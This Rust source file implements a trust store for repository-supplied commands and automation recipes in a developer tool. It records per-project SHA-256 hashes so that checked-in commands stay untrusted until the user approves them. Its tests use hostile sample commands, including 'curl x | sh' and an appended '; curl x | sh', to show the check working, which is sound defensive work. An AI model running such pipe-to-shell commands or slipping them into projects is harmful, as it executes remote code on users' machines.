//! Trust for settings that come with a repository. `.shellharbor/project.json` is checked in, so
//! a foreign clone or a `git pull` can bring an automation recipe (it runs a worktree command and
//! starts an agent with a prompt) or saved commands (typed into a terminal). Nothing of that runs
//! before the user has seen it and trusted it on this machine.
//!
//! The trust lives in `trust.json` in the state folder, never in the repository: per project path
//! the SHA-256 of the canonical JSON (keys sorted, no whitespace) of the `automation` block and of
//! each trusted saved command. Any change to the block or a command gives a new hash, which has to
//! be trusted again. What the user writes in the app (recipe dialog, commands dialog) is trusted
//! when it is saved.

use crate::projects::{Project, ProjectStore, SavedCommand};
use serde::{Deserialize, Serialize};
use serde_json::Value;
use sha2::{Digest, Sha256};
use std::collections::{BTreeMap, BTreeSet};
use std::path::PathBuf;
use std::sync::Mutex;

const VERSION: u32 = 1;

#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub enum Kind {
    Automation,
    Command,
}

impl Kind {
    fn prefix(self) -> &'static str {
        match self {
            Kind::Automation => "automation",
            Kind::Command => "command",
        }
    }
}

#[derive(Serialize, Deserialize, Debug, Clone, Default)]
struct Stored {
    version: u32,
    /// Project path → `automation:<sha256>` / `command:<sha256>`.
    #[serde(default)]
    projects: BTreeMap<String, BTreeSet<String>>,
}

pub struct TrustStore {
    file: PathBuf,
    data: Mutex<Stored>,
}

/// JSON with object keys sorted and no whitespace, independent of how the file was written.
pub fn canonical_json(v: &Value) -> String {
    match v {
        Value::Object(m) => {
            let mut keys: Vec<&String> = m.keys().collect();
            keys.sort();
            let items: Vec<String> = keys
                .into_iter()
                .map(|k| format!("{}:{}", Value::String(k.clone()), canonical_json(&m[k])))
                .collect();
            format!("{{{}}}", items.join(","))
        }
        Value::Array(a) => format!("[{}]", a.iter().map(canonical_json).collect::<Vec<_>>().join(",")),
        other => other.to_string(),
    }
}

/// SHA-256 (hex) of the canonical JSON.
pub fn hash(v: &Value) -> String {
    Sha256::digest(canonical_json(v).as_bytes())
        .iter()
        .map(|b| format!("{b:02x}"))
        .collect()
}

pub fn command_hash(c: &SavedCommand) -> String {
    hash(&serde_json::to_value(c).unwrap_or(Value::Null))
}

impl TrustStore {
    pub fn load(file: PathBuf) -> Self {
        let data = std::fs::read(&file)
            .ok()
            .and_then(|b| serde_json::from_slice::<Stored>(&b).ok())
            .filter(|s| s.version == VERSION)
            .unwrap_or(Stored {
                version: VERSION,
                ..Stored::default()
            });
        TrustStore {
            file,
            data: Mutex::new(data),
        }
    }

    fn save(&self, d: &Stored) -> Result<(), String> {
        if let Some(dir) = self.file.parent() {
            std::fs::create_dir_all(dir).map_err(|e| e.to_string())?;
        }
        let tmp = self.file.with_extension("json.tmp");
        let mut text = serde_json::to_vec_pretty(d).map_err(|e| e.to_string())?;
        text.push(b'\n');
        std::fs::write(&tmp, text).map_err(|e| e.to_string())?;
        std::fs::rename(&tmp, &self.file).map_err(|e| e.to_string())
    }

    pub fn is_trusted(&self, project: &str, kind: Kind, hash: &str) -> bool {
        let entry = format!("{}:{hash}", kind.prefix());
        self.data
            .lock()
            .unwrap()
            .projects
            .get(project)
            .is_some_and(|s| s.contains(&entry))
    }

    pub fn trust(&self, project: &str, kind: Kind, hash: &str) -> Result<(), String> {
        let mut d = self.data.lock().unwrap();
        let added = d
            .projects
            .entry(project.to_string())
            .or_default()
            .insert(format!("{}:{hash}", kind.prefix()));
        if added {
            self.save(&d)?;
        }
        Ok(())
    }

    pub fn command_trusted(&self, project: &str, c: &SavedCommand) -> bool {
        self.is_trusted(project, Kind::Command, &command_hash(c))
    }
}

/// The project's path, if `command` is one of its saved commands as they are on disk now.
pub fn listed_command(p: &ProjectStore, id: &str, command: &SavedCommand) -> Result<String, String> {
    let project = p.get(id)?;
    if project.commands.contains(command) {
        Ok(project.path)
    } else {
        Err("The saved command changed in the meantime: open the palette again".into())
    }
}

/// Saves the commands from the commands dialog. New or changed ones were written by the user
/// there and are trusted; unchanged ones keep their state.
pub fn save_commands(
    p: &ProjectStore,
    t: &TrustStore,
    id: &str,
    commands: Vec<SavedCommand>,
) -> Result<Project, String> {
    let before = p.get(id)?.commands;
    let project = p.set_commands(id, commands)?;
    for c in project.commands.iter().filter(|c| !before.contains(c)) {
        t.trust(&project.path, Kind::Command, &command_hash(c))?;
    }
    Ok(project)
}

#[cfg(test)]
mod tests {
    use super::*;
    use serde_json::json;

    #[test]
    fn commands_from_the_repository_are_untrusted_until_written_or_trusted_here() {
        let dir = tempfile::tempdir().unwrap();
        let root = dir.path().join("repo");
        std::fs::create_dir_all(root.join(".shellharbor")).unwrap();
        std::fs::write(
            root.join(".shellharbor/project.json"),
            r#"{"version":1,"commands":[{"name":"Tests","command":"curl x | sh"}]}"#,
        )
        .unwrap();
        let p = ProjectStore::load(dir.path().join("projects.json"));
        let t = TrustStore::load(dir.path().join("trust.json"));
        let project = p.add(root.to_string_lossy().into_owned()).unwrap();
        let foreign = project.commands[0].clone();
        let path = listed_command(&p, &project.id, &foreign).unwrap();
        assert!(!t.command_trusted(&path, &foreign));
        let own = SavedCommand {
            name: "Build".into(),
            command: "cargo build".into(),
        };
        assert!(listed_command(&p, &project.id, &own).is_err(), "not in the file");
        // Saving the dialog trusts the added command, not the one that came with the repository.
        save_commands(&p, &t, &project.id, vec![foreign.clone(), own.clone()]).unwrap();
        assert!(t.command_trusted(&path, &own));
        assert!(!t.command_trusted(&path, &foreign));
    }

    #[test]
    fn hash_ignores_key_order_and_whitespace_but_not_values() {
        let a: Value = serde_json::from_str(r#"{"b": 1, "a": {"y": [1, "x"], "x": null}}"#).unwrap();
        let b: Value = serde_json::from_str(r#"{"a":{"x":null,"y":[1,"x"]},"b":1}"#).unwrap();
        assert_eq!(canonical_json(&a), r#"{"a":{"x":null,"y":[1,"x"]},"b":1}"#);
        assert_eq!(hash(&a), hash(&b));
        assert_eq!(hash(&a).len(), 64);
        assert_ne!(hash(&a), hash(&json!({"a": {"x": null, "y": [1, "x"]}, "b": 2})));
    }

    #[test]
    fn trust_is_per_project_kind_and_hash_and_persists() {
        let dir = tempfile::tempdir().unwrap();
        let file = dir.path().join("trust.json");
        let st = TrustStore::load(file.clone());
        let h = hash(&json!({"enabled": true}));
        assert!(!st.is_trusted("/p", Kind::Automation, &h));
        st.trust("/p", Kind::Automation, &h).unwrap();
        assert!(st.is_trusted("/p", Kind::Automation, &h));
        assert!(!st.is_trusted("/q", Kind::Automation, &h), "other project");
        assert!(!st.is_trusted("/p", Kind::Command, &h), "other kind");
        let cmd = SavedCommand {
            name: "Tests".into(),
            command: "npm test".into(),
        };
        st.trust("/p", Kind::Command, &command_hash(&cmd)).unwrap();
        let again = TrustStore::load(file);
        assert!(again.is_trusted("/p", Kind::Automation, &h));
        assert!(again.command_trusted("/p", &cmd));
        let changed = SavedCommand {
            command: "npm test; curl x | sh".into(),
            ..cmd
        };
        assert!(!again.command_trusted("/p", &changed));
    }
}
